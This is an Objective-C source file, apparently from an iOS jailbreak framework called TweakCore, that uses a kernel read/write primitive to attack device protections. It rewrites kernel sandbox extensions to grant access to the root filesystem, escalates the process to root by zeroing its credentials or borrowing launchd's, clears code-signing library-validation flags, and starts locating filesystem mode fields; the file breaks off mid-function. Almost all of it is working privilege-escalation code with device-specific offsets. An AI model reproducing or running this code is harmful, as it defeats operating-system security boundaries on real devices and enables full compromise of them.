#import "TCSandbox.h"
#import "TCKernel.h"
#import "TCProcess.h"
#import "TCVirtualFS.h"
#import "TCFastExec.h"
#import "offsets_24a94425.h"
#import "duo_milestone.h"
#import "duo_worker_io.h"
#import "krw.h"
#import <dispatch/dispatch.h>
#import <pthread.h>
#import <fcntl.h>
#import <sys/stat.h>
#import <sys/stat.h>
#import <string.h>
#import <errno.h>
#import <unistd.h>
#import <limits.h>

extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);
#define TC_CS_OPS_STATUS 0
#define TC_CS_VALID 0x00000001u
#define TC_CS_ADHOC 0x00000002u
#define TC_CS_GET_TASK_ALLOW 0x00000004u
#define TC_CS_INSTALLER 0x00000008u
#define TC_CS_FORCED_LV 0x00000010u
#define TC_CS_HARD 0x00000100u
#define TC_CS_KILL 0x00000200u
#define TC_CS_RESTRICT 0x00000800u
#define TC_CS_ENFORCEMENT 0x00001000u
#define TC_CS_REQUIRE_LV 0x00002000u
#define TC_CS_RUNTIME 0x00010000u
#define TC_CS_LINKER_SIGNED 0x00020000u
#define TC_CS_PLATFORM_BINARY 0x04000000u
#define TC_CS_PLATFORM_PATH 0x08000000u
#define TC_CS_DEBUGGED 0x10000000u

static NSError *TCSandboxError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:@"TweakCore.Sandbox" code:code
        userInfo:@{NSLocalizedDescriptionKey: message ?: @"sandbox escape failed"}];
}

#if defined(__arm64e__)
static uint64_t __attribute__((naked)) TCXPACI(uint64_t value) {
    __asm__(".long 0xDAC143E0"); // xpaci x0
    __asm__("ret");
}
#else
static uint64_t TCXPACI(uint64_t value) { return value; }
#endif

static uint64_t TCStripSignedPointer(uint64_t value) {
    if (!value) return 0;
    if ((value & 0xFFFFFF0000000000ULL) == 0xFFFFFF0000000000ULL)
        return value;
    return TCXPACI(value);
}

static BOOL TCIsKernelPointer(uint64_t value);
static uint64_t TCStripSignedPointer(uint64_t value);

static uint32_t TCSandboxProcRoOffset(void) {
    const KRWDuoRemoteCallOffsets *o = KRWDuoRemoteCallOffsetsForCurrentTarget();
    return o && o->proc_ro ? o->proc_ro : 0x18;
}

static uint32_t TCSandboxUcredOffset(void) {
    const KRWDuoRemoteCallOffsets *o = KRWDuoRemoteCallOffsetsForCurrentTarget();
    return o && o->proc_ro_ucred ? o->proc_ro_ucred : 0x30;
}

static BOOL TCLooksLikeSandboxLabel(uint64_t label) {
    if (!TCIsKernelPointer(label)) return NO;
    uint64_t sbx = 0;
    if (![TCKernel.shared read64:label + 0x10 value:&sbx] || !TCIsKernelPointer(sbx))
        return NO;
    return YES;
}

static BOOL TCResolveUcredForProc(uint64_t proc, uint64_t *ucredOut) {
    uint64_t procRo = 0;
    if (!proc || ![TCKernel.shared read64:proc + TCSandboxProcRoOffset()
                                    value:&procRo] ||
        !TCIsKernelPointer(procRo)) return NO;
    const uint32_t knownOffset = TCSandboxUcredOffset();
    uint64_t ucred = 0;
    if ([TCKernel.shared read64:procRo + knownOffset value:&ucred] &&
        TCIsKernelPointer(ucred)) {
        uint64_t label = 0;
        if ([TCKernel.shared read64:ucred + 0x78 value:&label] &&
            TCLooksLikeSandboxLabel(TCStripSignedPointer(label))) {
            if (ucredOut) *ucredOut = ucred;
            return YES;
        }
    }
    // Layout discovery fallback: scan the proc_ro pointer window for exactly
    // one ucred candidate whose cr_label points at a valid sandbox label.
    uint8_t bytes[0x80] = {0};
    if (![TCKernel.shared readAddress:procRo buffer:bytes size:sizeof(bytes)])
        return NO;
    uint64_t found = 0;
    int matches = 0;
    for (size_t off = 0x10; off + 8 <= sizeof(bytes); off += 8) {
        uint64_t raw = 0;
        memcpy(&raw, bytes + off, sizeof(raw));
        uint64_t candidate = TCStripSignedPointer(raw);
        if (!TCIsKernelPointer(candidate)) continue;
        uint64_t label = 0;
        if (![TCKernel.shared read64:candidate + 0x78 value:&label]) continue;
        if (!TCLooksLikeSandboxLabel(TCStripSignedPointer(label))) continue;
        found = candidate;
        matches++;
    }
    if (matches != 1 || !found) return NO;
    if (ucredOut) *ucredOut = found;
    return YES;
}

static BOOL TCIsKernelPointer(uint64_t value) {
    if (!value) return NO;
    uint64_t normalized = value | 0x0f00000000000000ULL;
    // iPhone14,2 / 24A446 A15 kernel VA window.
    return normalized >= 0xffffffdc00000000ULL &&
           normalized <= 0xfffffffbffffffffULL;
}

static BOOL TCReadPointer(uint64_t address, uint64_t *out) {
    uint64_t raw = 0;
    if (![TCKernel.shared read64:address value:&raw] || !raw) return NO;
    uint64_t decoded = TCStripSignedPointer(raw);
    if (!TCIsKernelPointer(decoded)) return NO;
    if (out) *out = decoded;
    return YES;
}

static BOOL TCReadBuffer(uint64_t address, void *buffer, size_t size) {
    return [TCKernel.shared readAddress:address buffer:buffer size:size];
}

static BOOL TCWriteBufferChecked(uint64_t address, const void *buffer, size_t size) {
    if (![TCKernel.shared writeBuffer:address input:buffer size:size]) return NO;
    uint8_t readback[64] = {0};
    if (size > sizeof(readback)) return NO;
    if (!TCReadBuffer(address, readback, size)) return NO;
    return memcmp(readback, buffer, size) == 0;
}

static BOOL TCWrite64Checked(uint64_t address, uint64_t value) {
    // Prefer observed/exact qword write; fall back to buffer write.
    if ([TCKernel.shared write64:address value:value observed:NO]) {
        uint64_t verify = 0;
        if (TCReadBuffer(address, &verify, sizeof(verify)) && verify == value)
            return YES;
    }
    if (TCWriteBufferChecked(address, &value, sizeof(value))) return YES;
    return NO;
}

// Layouts from Cyanide's sandbox_research.h (confirmed on-device technique).
typedef struct {
    void *profile;
    uint64_t flags;
    uint64_t extension_set;
    uint64_t mem_usage;
    uint64_t mem_limit;
    uint64_t refcnt_area_1;
    uint64_t refcnt_area_2;
    uint64_t sb_flags2;
    uint64_t sb_data1;
    uint64_t sb_data2;
    uint64_t capacity;
    uint64_t extra_ptr;
    uint64_t sb_data3;
} TCSandboxLabel;

typedef struct {
    uint64_t type_buckets[9];
    uint64_t sc_buckets[9];
    uint64_t handle_counter;
    uint64_t ext_lock[2];
} TCExtensionSet;

typedef struct {
    uint64_t next;
    uint64_t ext_list_head;
    uint64_t class_name;
} TCExtensionClassNode;

typedef struct {
    uint64_t next;
    uint64_t handle;
    uint64_t inline_data[4];
    uint32_t refcnt;
    uint8_t type;
    uint8_t flags;
    uint16_t pad36;
    uint64_t refgrp;
    uint64_t data_ptr;
    uint64_t path_len;
    uint8_t consumed;
    uint8_t storage_class;
    uint8_t pad52[2];
    uint32_t st_dev;
    uint64_t st_ino;
    uint64_t reserved;
    uint64_t sc_prev;
    uint64_t sc_next;
} TCExtension;

static BOOL TCGrantRootToLabel(uint64_t label, NSError **error) {
    uint64_t sbx = 0;
    if (!TCReadBuffer(label + 0x10, &sbx, sizeof(sbx)) || !TCIsKernelPointer(sbx)) {
        if (error) *error = TCSandboxError(1, @"invalid sandbox label pointer");
        return NO;
    }
    TCSandboxLabel sbLabel = {0};
    if (!TCReadBuffer(sbx, &sbLabel, sizeof(sbLabel)) ||
        !TCIsKernelPointer(sbLabel.extension_set)) {
        if (error) *error = TCSandboxError(2, @"invalid sandbox_label.extension_set");
        return NO;
    }
    uint64_t extSetPtr = sbLabel.extension_set;
    TCExtensionSet extSet = {0};
    if (!TCReadBuffer(extSetPtr, &extSet, sizeof(extSet))) {
        if (error) *error = TCSandboxError(3, @"could not read extension_set");
        return NO;
    }
    const char *newClass = "com.apple.app-sandbox.read-write";
    BOOL applied = NO;
    for (int pass = 0; pass < 2 && !applied; ++pass) {
        for (int i = 0; i < 9 && !applied; ++i) {
            uint64_t classNodePtr = extSet.type_buckets[i];
            if (!TCIsKernelPointer(classNodePtr)) continue;
            TCExtensionClassNode node = {0};
            if (!TCReadBuffer(classNodePtr, &node, sizeof(node))) continue;
            uint64_t classNamePtr = TCStripSignedPointer(node.class_name);
            if (!TCIsKernelPointer(classNamePtr)) continue;
            char className[128] = {0};
            if (!TCReadBuffer(classNamePtr, className, sizeof(className) - 1)) continue;
            BOOL isContainer = strstr(className, "com.apple.sandbox.container") != NULL;
            if (pass == 0 && !isContainer) continue;
            if (pass == 1 && isContainer) continue;
            uint64_t extPtr = TCStripSignedPointer(node.ext_list_head);
            if (!TCIsKernelPointer(extPtr)) continue;
            TCExtension ext = {0};
            if (!TCReadBuffer(extPtr, &ext, sizeof(ext))) continue;
            uint64_t extDataPtr = TCStripSignedPointer(ext.data_ptr);
            if (!TCIsKernelPointer(extDataPtr)) continue;
            if (ext.path_len == 0 || ext.path_len > 0x10000) continue;

            uint8_t originalPath[48] = {0};
            if (!TCReadBuffer(extDataPtr, originalPath, sizeof(originalPath))) continue;
            TCExtensionClassNode originalNode = node;
            uint8_t originalExtensionTail[16] = {0};
            if (!TCReadBuffer(extPtr + 0x50, originalExtensionTail,
                              sizeof(originalExtensionTail))) continue;
            uint64_t originalBucket0 = extSet.type_buckets[0];

            uint8_t pathAndClass[2 + 64] = {0};
            pathAndClass[0] = '/';
            pathAndClass[1] = '\0';
            size_t classLen = strlen(newClass);
            memcpy(pathAndClass + 2, newClass, classLen + 1);
            size_t writeLen = 2 + classLen + 1;
            BOOL ok = TCWriteBufferChecked(extDataPtr, pathAndClass, writeLen);
            if (ok) {
                // Update the class_name pointer while preserving the rest of
                // the zone node.
                uint64_t newClassPtr = extDataPtr + 2;
                uint8_t nodeBytes[0x20] = {0};
                memcpy(nodeBytes, &node, sizeof(node));
                memcpy(nodeBytes + 0x10, &newClassPtr, sizeof(newClassPtr));
                ok = TCWriteBufferChecked(classNodePtr, nodeBytes, sizeof(nodeBytes));
            }
            if (ok) {
                struct stat st = {0};
                if (stat("/", &st) != 0) {
                    ok = NO;
                } else {
                    uint8_t tail[16] = {0};
                    tail[0] = 1; // consumed
                    tail[1] = 0x02; // SC_ISSUED
                    uint32_t dev = (uint32_t)st.st_dev;
                    uint64_t ino = (uint64_t)st.st_ino;
                    memcpy(tail + 4, &dev, sizeof(dev));
                    memcpy(tail + 8, &ino, sizeof(ino));
                    ok = TCWriteBufferChecked(extPtr + 0x50, tail, sizeof(tail));
                    if (ok) ok = TCWrite64Checked(extPtr + 0x48, 1); // path_len
                }
            }
            if (ok) ok = TCWrite64Checked(extSetPtr + 0, classNodePtr);
            if (!ok) {
                TCWrite64Checked(extSetPtr + 0, originalBucket0);
                TCWriteBufferChecked(extPtr + 0x50, originalExtensionTail,
                                     sizeof(originalExtensionTail));
                TCWrite64Checked(extPtr + 0x48, ext.path_len);
                TCWriteBufferChecked(classNodePtr, &originalNode, sizeof(originalNode));
                TCWriteBufferChecked(extDataPtr, originalPath, sizeof(originalPath));
                if (error) *error = TCSandboxError(4,
                    @"sandbox extension write verification failed");
                return NO;
            }
            applied = YES;
        }
    }
    if (applied) return YES;
    if (error) *error = TCSandboxError(5,
        @"no com.apple.sandbox.container extension found");
    return NO;
}

BOOL TCSandboxGrantRootAccessToProc(uint64_t procAddress, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready || !TCIsKernelPointer(procAddress)) {
        if (error) *error = TCSandboxError(10, @"KRW is not ready or bad proc pointer");
        return NO;
    }
    uint64_t procRo = 0, ucred = 0, labelRaw = 0;
    if (!TCReadBuffer(procAddress + TCSandboxProcRoOffset(), &procRo, sizeof(procRo)) ||
        !TCIsKernelPointer(procRo)) {
        if (error) *error = TCSandboxError(11, @"invalid proc_ro pointer");
        return NO;
    }
    if (!TCResolveUcredForProc(procAddress, &ucred)) {
        if (error) *error = TCSandboxError(12, @"invalid ucred pointer");
        return NO;
    }
    if (!TCReadBuffer(ucred + 0x78, &labelRaw, sizeof(labelRaw))) {
        if (error) *error = TCSandboxError(13, @"invalid cred label");
        return NO;
    }
    uint64_t label = TCStripSignedPointer(labelRaw);
    if (!TCIsKernelPointer(label)) {
        if (error) *error = TCSandboxError(14, @"cred label is not a kernel pointer");
        return NO;
    }
    return TCGrantRootToLabel(label, error);
}

BOOL TCSandboxGrantRootAccessToPID(pid_t pid, NSError **error) {
    if (pid <= 1) {
        if (error) *error = TCSandboxError(20, @"invalid target pid");
        return NO;
    }
    TCProcessInfo *proc = [TCProcess.shared processForPID:pid];
    if (!proc || !TCIsKernelPointer(proc.procAddress)) {
        if (error) *error = TCSandboxError(21, @"target process not found");
        return NO;
    }
    return TCSandboxGrantRootAccessToProc(proc.procAddress, error);
}

BOOL TCSandboxEscapeSelf(NSError **error) {
    // Always attempt the extension rewrite. Choosing the shared /var/mobile
    // TweakCore root only proves that directory is writable; the app sandbox
    // may still block /var, /var/jb and cross-container dylib access, which is
    // exactly what makes target dlopen() return EPERM.
    NSError *escapeError = nil;
    if (TCSandboxGrantRootAccessToPID(getpid(), &escapeError)) {
        [TCFastExecRecordMetric(@"sandbox.self_escape.ok", 1)];
        return YES;
    }
    if (TCVirtualFS.shared.usingRealSystemPath) {
        // Best-effort fallback: the shared root itself is writable, so keep
        // going but record that the wider escape failed.
        [TCFastExecRecordMetric(@"sandbox.self_escape.fallback", 1]);
        return YES;
    }
    [TCFastExecRecordMetric(@"sandbox.self_escape.failed", 1]);
    if (error) *error = escapeError;
    return NO;
}

BOOL TCSandboxVerifySelfAccess(NSError **error) {
    NSFileManager *fm = NSFileManager.defaultManager;
    NSString *root = TCVirtualFS.shared.rootPath;
    [fm createDirectoryAtPath:root withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *probe = [root stringByAppendingPathComponent:@".access-probe"];
    NSData *data = [NSData dataWithBytes:"ok" length:2];
    if (![data writeToFile:probe options:NSDataWritingAtomic error:error]) {
        if (error && !*error)
            *error = TCSandboxError(50, @"TweakCore root is not writable");
        return NO;
    }
    [fm removeItemAtPath:probe error:nil];
    struct stat st = {0};
    if (lstat("/var/jb", &st) != 0) {
        if (error) *error = TCSandboxError(51,
            [NSString stringWithFormat:@"/var/jb unavailable: %s", strerror(errno)]);
        return NO;
    }
    return YES;
}

static NSString *gTCRootChainMode = @"none";
static uint64_t gTCRootChainSavedUcred = 0;
static uint64_t gTCRootChainUcredSlot = 0;

BOOL TCAdvancedExecHasRealRoot(void) {
    return getuid() == 0 && geteuid() == 0;
}

NSString *TCAdvancedExecRootChainMode(void) {
    return gTCRootChainMode ?: @"none";
}

static BOOL TCResolveLaunchdAndSelf(uint64_t *selfOut, uint64_t *launchdOut,
                                    NSError **error) {
    TCProcessInfo *selfProc = [TCProcess.shared processForPID:getpid()];
    TCProcessInfo *launchdProc = [TCProcess.shared processForPID:1];
    if (!selfProc || !TCIsKernelPointer(selfProc.procAddress)) {
        if (error) *error = TCSandboxError(61, @"could not resolve current proc");
        return NO;
    }
    if (!launchdProc || !TCIsKernelPointer(launchdProc.procAddress)) {
        if (error) *error = TCSandboxError(61, @"could not resolve launchd proc");
        return NO;
    }
    *selfOut = selfProc.procAddress;
    *launchdOut = launchdProc.procAddress;
    return YES;
}

// Stage 2: borrow launchd's root+unsandboxed ucred pointer into our
// proc_ro->p_ucred slot. This is the Cyanide/Lara technique; it can fail on
// SPTM builds where proc_ro is read-only, in which case we restore and fall
// through to the launchd RemoteCall helper stage.
static BOOL TCAdvancedExecTryBorrowLaunchdUcred(NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    uint64_t selfProc = 0, launchdProc = 0;
    NSError *resolveError = nil;
    if (!TCResolveLaunchdAndSelf(&selfProc, &launchdProc, &resolveError)) {
        if (error) *error = resolveError;
        return NO;
    }
    uint64_t selfRo = 0, launchdRo = 0;
    if (!TCReadBuffer(selfProc + TCSandboxProcRoOffset(), &selfRo, sizeof(selfRo)) ||
        !TCReadBuffer(launchdProc + TCSandboxProcRoOffset(), &launchdRo, sizeof(launchdRo)) ||
        !TCIsKernelPointer(selfRo) || !TCIsKernelPointer(launchdRo)) {
        if (error) *error = TCSandboxError(63, @"invalid proc_ro for launchd borrow");
        return NO;
    }
    const uint64_t slot = selfRo + TCSandboxUcredOffset();
    uint64_t currentCred = 0, launchdCred = 0;
    if (!TCResolveUcredForProc(selfProc, &currentCred) ||
        !TCResolveUcredForProc(launchdProc, &launchdCred) ||
        !TCIsKernelPointer(currentCred) || !TCIsKernelPointer(launchdCred)) {
        if (error) *error = TCSandboxError(64, @"invalid ucred pointers for launchd borrow");
        return NO;
    }
    if (!gTCRootChainSavedUcred) {
        gTCRootChainSavedUcred = currentCred;
        gTCRootChainUcredSlot = slot;
    }
    if (!TCWrite64Checked(slot, launchdCred)) {
        if (error) *error = TCSandboxError(65,
            @"launchd ucred borrow write failed (proc_ro is read-only on this build)");
        return NO;
    }
    uint64_t verify = 0;
    BOOL readBack = TCReadBuffer(slot, &verify, sizeof(verify));
    if (!readBack || verify != launchdCred) {
        [kernel write64:slot value:currentCred observed:NO];
        if (error) *error = TCSandboxError(66,
            @"launchd ucred borrow did not stick (SPTM protected)");
        return NO;
    }
    // Refresh libc credentials and check the kernel-visible identity.
    (void)setuid(0);
    (void)setgid(0);
    if (!TCAdvancedExecHasRealRoot()) {
        // The ucred swap may only affect the next syscall boundary; verify the
        // raw pointer is still ours before accepting the chain.
        uint64_t after = 0;
        if (!TCReadBuffer(slot, &after, sizeof(after)) || after != launchdCred) {
            [kernel write64:slot value:currentCred observed:NO];
            if (error) *error = TCSandboxError(67,
                @"launchd ucred borrow rolled back (uid did not become 0)");
            return NO;
        }
    }
    gTCRootChainMode = @"launchd-ucred";
    return YES;
}

// Stage 1: mutate our own ucred posix_cred uid/gid block to 0.
static BOOL TCAdvancedExecTrySelfUcredBlock(NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    TCProcessInfo *selfProc = [TCProcess.shared processForPID:getpid()];
    if (!selfProc || !TCIsKernelPointer(selfProc.procAddress)) {
        if (error) *error = TCSandboxError(61, @"could not resolve current proc");
        return NO;
    }
    uint64_t procRo = 0, ucred = 0;
    if (!TCReadBuffer(selfProc.procAddress + TCSandboxProcRoOffset(),
                      &procRo, sizeof(procRo)) ||
        !TCIsKernelPointer(procRo)) {
        if (error) *error = TCSandboxError(62, @"invalid proc_ro for root escalation");
        return NO;
    }
    if (!TCResolveUcredForProc(selfProc.procAddress, &ucred)) {
        if (error) *error = TCSandboxError(63, @"invalid ucred for root escalation");
        return NO;
    }
    uint8_t cred[0x100] = {0};
    if (!TCReadBuffer(ucred, cred, sizeof(cred))) {
        if (error) *error = TCSandboxError(64, @"could not read ucred");
        return NO;
    }
    const uint32_t mobileUID = 501;
    int foundOffset = -1;
    int matches = 0;
    for (size_t off = 0x10; off + 6 * sizeof(uint32_t) <= sizeof(cred); off += 4) {
        BOOL run = YES;
        for (int i = 0; i < 6; ++i) {
            uint32_t value = 0;
            memcpy(&value, cred + off + (size_t)i * 4, sizeof(value));
            if (value != mobileUID) { run = NO; break; }
        }
        if (run) { foundOffset = (int)off; matches++; }
    }
    if (matches == 0) {
        for (size_t off = 0x10; off + 4 * sizeof(uint32_t) <= sizeof(cred); off += 4) {
            uint32_t v0 = 0, v1 = 0, v2 = 0, v3 = 0;
            memcpy(&v0, cred + off, 4);
            memcpy(&v1, cred + off + 4, 4);
            memcpy(&v2, cred + off + 8, 4);
            memcpy(&v3, cred + off + 12, 4);
            if (v0 == mobileUID && v1 == mobileUID &&
                v2 == mobileUID && v3 == mobileUID) {
                foundOffset = (int)off;
                matches++;
            }
        }
    }
    if (matches != 1 || foundOffset < 0) {
        if (error) *error = TCSandboxError(65,
            [NSString stringWithFormat:
                @"ucred credential layout ambiguous or already changed (matches=%d uid=%u)",
                matches, getuid()]);
        return NO;
    }
    uint32_t zeros[6] = {0};
    if (!TCWriteBufferChecked(ucred + (uint64_t)foundOffset,
                              zeros, sizeof(zeros))) {
        if (error) *error = TCSandboxError(66,
            @"could not write root credentials (verified write failed)");
        return NO;
    }
    uint8_t verify[24] = {0};
    if (!TCReadBuffer(ucred + (uint64_t)foundOffset, verify, sizeof(verify))) {
        if (error) *error = TCSandboxError(67, @"could not verify root credentials");
        return NO;
    }
    for (size_t i = 0; i < sizeof(verify); ++i) {
        if (verify[i] != 0) {
            if (error) *error = TCSandboxError(68, @"root credential readback mismatch");
            return NO;
        }
    }
    (void)setuid(0);
    (void)setgid(0);
    (void)kernel;
    gTCRootChainMode = @"self-ucred";
    return YES;
}

BOOL TCAdvancedExecAttemptRealRoot(NSError **error) {
    if (TCAdvancedExecHasRealRoot()) return YES;
    if (!TCKernel.shared.ready) {
        if (error) *error = TCSandboxError(60, @"KRW is not ready for root escalation");
        return NO;
    }
    // Stage 1: our own ucred posix credential block.
    NSError *stage1Error = nil;
    if (TCAdvancedExecTrySelfUcredBlock(&stage1Error)) {
        [TCFastExecRecordMetric(@"advancedexec.root.cred_ok", 1)];
        return YES;
    }
    [TCFastExecRecordMetric(@"advancedexec.root.cred_failed", 1)];
    // Stage 2: borrow launchd's root+unsandboxed ucred pointer.
    NSError *stage2Error = nil;
    if (TCAdvancedExecTryBorrowLaunchdUcred(&stage2Error)) {
        [TCFastExecRecordMetric(@"advancedexec.root.launchd_borrow_ok", 1)];
        return YES;
    }
    // Stage 3 is the launchd RemoteCall helper executed by the watcher on
    // demand for privileged file operations. Record that the in-process uid
    // chain is unavailable so the UI/log explains why uid stays 501.
    gTCRootChainMode = @"launchd-helper";
    [TCFastExecRecordMetric(@"advancedexec.root.launchd_helper_mode", 1)];
    if (error) *error = TCSandboxError(69,
        [NSString stringWithFormat:@"uid escalation unavailable (stage1=%@; stage2=%@)",
            stage1Error.localizedDescription ?: @"failed",
            stage2Error.localizedDescription ?: @"failed"]);
    return NO;
}

NSString *TCAdvancedExecRootEnvironmentStatus(void) {
    NSMutableString *out = [NSMutableString string];
    NSFileManager *fm = NSFileManager.defaultManager;
    NSString *root = TCVirtualFS.shared.rootPath;
    BOOL rootWritable = [fm isWritableFileAtPath:root];
    if (!rootWritable) {
        [fm createDirectoryAtPath:root withIntermediateDirectories:YES attributes:nil error:nil];
        NSString *probe = [root stringByAppendingPathComponent:@".status-probe"];
        rootWritable = [@"ok" writeToFile:probe atomically:YES encoding:NSUTF8StringEncoding error:nil];
        [fm removeItemAtPath:probe error:nil];
    }
    struct stat jb = {0};
    BOOL jbExists = lstat("/var/jb", &jb) == 0;
    BOOL jbLink = jbExists && S_ISLNK(jb.st_mode);
    [out appendFormat:@"root=%@ writable=%d
", root, rootWritable];
    [out appendFormat:@"/var/jb=%d symlink=%d target=%@
", jbExists, jbLink,
        jbLink ? ([[NSString stringWithContentsOfFile:@"/var/jb"] description] ?: @"?") : @"none"];
    [out appendFormat:@"rootfs=%@
", TCVirtualFS.shared.jbRootPath];
    return out;
}

BOOL TCDisableLibraryValidation(pid_t pid, uint64_t procAddress, NSError **error) {
    if (![TCKernel.shared isReady] || !TCIsKernelPointer(procAddress)) {
        if (error) *error = TCSandboxError(30, @"KRW not ready for CS flags");
        return NO;
    }
    uint32_t status = 0;
    BOOL haveStatus = csops(pid, TC_CS_OPS_STATUS, &status, sizeof(status)) == 0;
    uint64_t procRo = 0;
    if (!TCReadBuffer(procAddress + TCSandboxProcRoOffset(), &procRo, sizeof(procRo)) ||
        !TCIsKernelPointer(procRo)) {
        if (error) *error = TCSandboxError(32, @"invalid proc_ro for CS flags");
        return NO;
    }
    // p_csflags lives in proc_ro's proc_data group before p_ucred (0x30 on
    // this A15 build). Scan the small candidate window and match the live
    // csops status; refuse to write when the match is ambiguous.
    const uint64_t scanStart = procRo + 0x10;
    const size_t scanSize = 0x40;
    uint8_t bytes[0x40] = {0};
    if (!TCReadBuffer(scanStart, bytes, scanSize)) {
        if (error) *error = TCSandboxError(33, @"could not read proc_ro flags");
        return NO;
    }
    uint32_t knownMask = TC_CS_VALID | TC_CS_ADHOC | TC_CS_GET_TASK_ALLOW |
        TC_CS_INSTALLER | TC_CS_FORCED_LV | TC_CS_HARD | TC_CS_KILL |
        TC_CS_RESTRICT | TC_CS_ENFORCEMENT | TC_CS_REQUIRE_LV |
        TC_CS_RUNTIME | TC_CS_LINKER_SIGNED | TC_CS_PLATFORM_BINARY |
        TC_CS_PLATFORM_PATH | TC_CS_DEBUGGED;
    uint32_t compare = status & knownMask;
    uint32_t extra = TC_CS_ENFORCEMENT | TC_CS_PLATFORM_BINARY | TC_CS_PLATFORM_PATH;
    int matchOffset = -1;
    int matches = 0;
    if (haveStatus) {
        for (size_t off = 0; off + sizeof(uint32_t) <= scanSize; off += 4) {
            uint32_t w = 0;
            memcpy(&w, bytes + off, sizeof(w));
            if ((w & ~knownMask) != 0) continue;
            if ((w & TC_CS_VALID) == 0) continue;
            uint32_t candidateCompare = w | extra;
            if ((candidateCompare & ~TC_CS_REQUIRE_LV) == (compare & ~TC_CS_REQUIRE_LV)) {
                matchOffset = (int)(scanStart + off);
                matches++;
            }
        }
    }
    if (!haveStatus || matches == 0) {
        // csops across processes is restricted on some sandbox profiles.
        // Fall back to locating the unique valid CS flags word that actually
        // carries a library-validation bit (Require or Forced LV).
        matches = 0;
        matchOffset = -1;
        for (size_t off = 0; off + sizeof(uint32_t) <= scanSize; off += 4) {
            uint32_t w = 0;
            memcpy(&w, bytes + off, sizeof(w));
            if ((w & ~knownMask) != 0) continue;
            if ((w & TC_CS_VALID) == 0) continue;
            if ((w & (TC_CS_REQUIRE_LV | TC_CS_FORCED_LV)) == 0) continue;
            matchOffset = (int)(scanStart + off);
            matches++;
        }
        if (matches == 0) {
            // No LV bit anywhere in the candidate window: nothing to clear.
            return YES;
        }
    }
    if (matches != 1 || matchOffset < 0) {
        if (error) *error = TCSandboxError(34,
            [NSString stringWithFormat:
                @"CS flags discovery ambiguous (matches=%d status=0x%x csops=%d)",
                matches, status, haveStatus ? 1 : 0]);
        return NO;
    }
    uint32_t current = 0;
    memcpy(&current, bytes + (matchOffset - (int)scanStart), sizeof(current));
    uint32_t newFlags = current & ~(TC_CS_REQUIRE_LV | TC_CS_FORCED_LV);
    if (newFlags == current) {
        // Already not library-validation restricted.
        return YES;
    }
    uint64_t aligned = (uint64_t)matchOffset & ~UINT64_C(7);
    unsigned shift = (unsigned)(((uint64_t)matchOffset & 7) * 8);
    uint64_t qword = 0;
    if (!TCReadBuffer(aligned, &qword, sizeof(qword))) {
        if (error) *error = TCSandboxError(35, @"could not read CS flags qword");
        return NO;
    }
    uint64_t mask = UINT64_C(0xffffffff) << shift;
    uint64_t updated = (qword & ~mask) | ((uint64_t)newFlags << shift);
    if (!TCWrite64Checked(aligned, updated)) {
        if (error) *error = TCSandboxError(36, @"could not clear CS_REQUIRE_LV");
        return NO;
    }
    uint64_t verify = 0;
    if (!TCReadBuffer(aligned, &verify, sizeof(verify)) ||
        (uint32_t)((verify >> shift) & 0xffffffff) != newFlags) {
        if (error) *error = TCSandboxError(37, @"CS flags readback mismatch");
        return NO;
    }
    return YES;
}

static BOOL TCVnodeForFD(int fd, uint64_t *vnodeOut) {
    TCProcessInfo *selfProc = [TCProcess.shared processForPID:getpid()];
    if (!selfProc || !TCIsKernelPointer(selfProc.procAddress)) return NO;
    uint64_t proc = selfProc.procAddress;
    uint64_t ofilesRaw = 0;
    // proc->p_fd (embedded filedesc at +0xd0) -> fd_ofiles (+0x28)
    if (!TCReadBuffer(proc + 0xd0 + 0x28, &ofilesRaw, sizeof(ofilesRaw)))
        return NO;
    uint64_t ofiles = TCStripSignedPointer(ofilesRaw);
    if (!TCIsKernelPointer(ofiles)) return NO;
    uint64_t fileprocRaw = 0;
    if (!TCReadBuffer(ofiles + (uint64_t)fd * 8, &fileprocRaw, sizeof(fileprocRaw)))
        return NO;
    uint64_t fileproc = TCStripSignedPointer(fileprocRaw);
    if (!TCIsKernelPointer(fileproc)) return NO;
    uint64_t fpGlobRaw = 0;
    if (!TCReadBuffer(fileproc + 0x10, &fpGlobRaw, sizeof(fpGlobRaw))) return NO;
    uint64_t fpGlob = TCStripSignedPointer(fpGlobRaw);
    if (!TCIsKernelPointer(fpGlob)) return NO;
    uint64_t vnodeRaw = 0;
    if (!TCReadBuffer(fpGlob + 0x38, &vnodeRaw, sizeof(vnodeRaw))) return NO;
    uint64_t vnode = TCStripSignedPointer(vnodeRaw);
    if (!TCIsKernelPointer(vnode)) return NO;
    if (vnodeOut) *vnodeOut = vnode;
    return YES;
}

static BOOL TCAPFSFindModeField(uint64_t vnode, const char *path,
                                uint64_t *fsnodeOut, int *modeOffsetOut,
                                uint64_t *modeWordOut) {
    struct stat st = {0};
    if (stat(path, &st) != 0) return NO;
    uint16_t wantMode = (uint16_t)(st.st_mode & 0xffff);
    uint8_t vnodeBytes[0x200] = {0};
    if (!TCReadBuffer(vnode, vnodeBytes, sizeof(vnodeBytes))) return NO;
    uint64_t foundNode = 0;
    int foundOffset = -1;
    uint64_t foundWord = 0;
    int matches = 0;
    for (size_t voff = 0; voff + 8 <= sizeof(vnodeBytes); voff += 8) {
        uint64_t ptr = 0;
        memcpy(&ptr, vnodeBytes + voff, sizeof(ptr));
        ptr = TCStripSignedPointer(ptr);
        if (!TCIsKernelPointer(ptr)) continue;
        uint8_t fsBytes[0x1c0] = {0};
        if (!TCReadBuffer(ptr, fsBytes, sizeof(fsBytes))) continue;
        for (size_t foff = 0x40; foff + 12 <= sizeof(fsBytes); foff += 4) {
            uint32_t uid = 0, gid = 0;
            uint16_t mode = 0;
            memcpy(&uid, fsBytes + foff, 4);
            memcpy(&gid, fsBytes + foff + 4, 4);
            memcpy(&mode, fsBytes + foff + 8, 2);
            if (uid != st.st_uid || gid != st.st_gid || mode != wantMode) continue;
            uint64_t word = 0;
            memcpy(&word, fsBytes + foff + 8, sizeof(word));
            matches++;
            foundNode = ptr;
            foundOffset = (int)(foff + 8);
            foundWord = word;
            if (matches > 1) return NO; // ambiguous: fail closed
        }
    }
    if (matches != 1 || !foundNode || foundOffset < 0) return NO;
    if (fsnodeOut) *fsnodeOut = foundNode;
    if (modeOffsetOut) *modeOffsetOut = foundOffset;
